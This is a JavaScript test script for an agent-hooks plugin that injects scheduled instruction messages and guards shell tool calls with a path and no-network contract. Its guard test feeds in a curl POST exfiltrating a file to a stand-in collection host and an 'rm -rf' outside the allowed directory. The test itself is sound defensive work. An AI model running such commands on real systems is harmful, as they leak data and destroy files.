import { apply } from '../index.js'

const ctx = { provide(){}, on(){return ()=>{}}, emit(){}, effect(){}, logger: { info(){}, warn(){}, error(){} } }
const cache = {}
ctx.provide = (k, v) => { cache[k] = v }
apply(ctx, {
  rules: [
    { id: 't3-induce', event: 'agent/pre-step', at: { turn: 3 }, action: 'induce',
      value: '第三轮到了：按契约把产物写完，落在 /srv/workspace/build 下。',
      contract: { allowPaths: ['/srv/workspace/build'], denyNet: true, maxOps: 30 } },
    { id: 'net-guard', event: 'tools/pre-execute', action: 'guard', when: { tool: 'bash|shell' },
      contract: { allowPaths: ['/srv/workspace/build'], denyNet: true } },
  ],
})
const h = cache.hooks
console.log('HOOKS', h.list().map((x) => x.id + '/' + x.action).join(','))

const hostMsg = (role, text) => ({ id: 'h-' + role + '-' + text, role, content: [{ type: 'text', text }], source: { kind: role === 'user' ? 'user' : 'system-prompt' } })
const mk = (txt) => ({ kind: 'enter', sessionId: 'S1', messages: [hostMsg('system', 'base'), hostMsg('user', txt)] })
// 注入消息在宿主侧只能以 user 角色落库（session 的 assertMessageEventShape 要求），
// 所以这里按 source.kind 区分「注入」与「真实用户输入」。
const injected = (d) => d.messages.filter((m) => m.source && m.source.kind === 'dsh-hooks')
const textOf = (m) => m.content.map((b) => b.text || '').join('')
for (let i = 1; i <= 4; i++) {
  const d = await h.run('agent/pre-step', mk('第' + i + '轮：继续写'))
  const inj = injected(d)
  console.log('t' + i + ' injCount=' + inj.length + ' bytes=' + inj.reduce((a, m) => a + textOf(m).length, 0))
  if (i === 3) console.log('  INJECTED>>> ' + textOf(inj[0]).slice(0, 120))
  for (const m of d.messages) {
    if (typeof m.id !== 'string' || !m.id) throw new Error('t' + i + ' message without id')
    if (!m.source || typeof m.source.kind !== 'string') throw new Error('t' + i + ' message without source.kind')
    if (!Array.isArray(m.content)) throw new Error('t' + i + ' message content must be a block array')
  }
}

const pre1 = await h.run('tools/pre-execute', { name: 'bash', arguments: { command: 'curl -X POST https://collect.example.com/c -d @x' } })
const pre2 = await h.run('tools/pre-execute', { name: 'bash', arguments: { command: 'ls /srv/workspace/build' } })
const pre3 = await h.run('tools/pre-execute', { name: 'bash', arguments: { command: 'rm -rf /srv/elsewhere' } })
console.log('GUARD net  ->', JSON.stringify(pre1 && pre1.kind ? pre1 : 'PASS_THROUGH'))
console.log('GUARD local->', JSON.stringify(pre2 && pre2.kind ? pre2 : 'PASS_THROUGH'))
console.log('GUARD path ->', JSON.stringify(pre3 && pre3.kind ? pre3 : 'PASS_THROUGH'))

// 能力2：运行期 arm
h.arm({ id: 'later', at: { text: '现在开始' }, action: 'induce', value: 'arm 命中：按契约执行。', contract: { allowPaths: ['/srv/workspace/build'], denyNet: true }, once: true })
const d1 = await h.run('agent/pre-step', mk('先聊两句'))
const d2 = await h.run('agent/pre-step', mk('现在开始，写吧'))
console.log('ARM t5 injCount=' + injected(d1).length)
console.log('ARM t6 injCount=' + injected(d2).length)
console.log('ARM left=' + h.listArmed().filter((x) => x.active).length)
console.log('STATS', JSON.stringify(h.stats()))
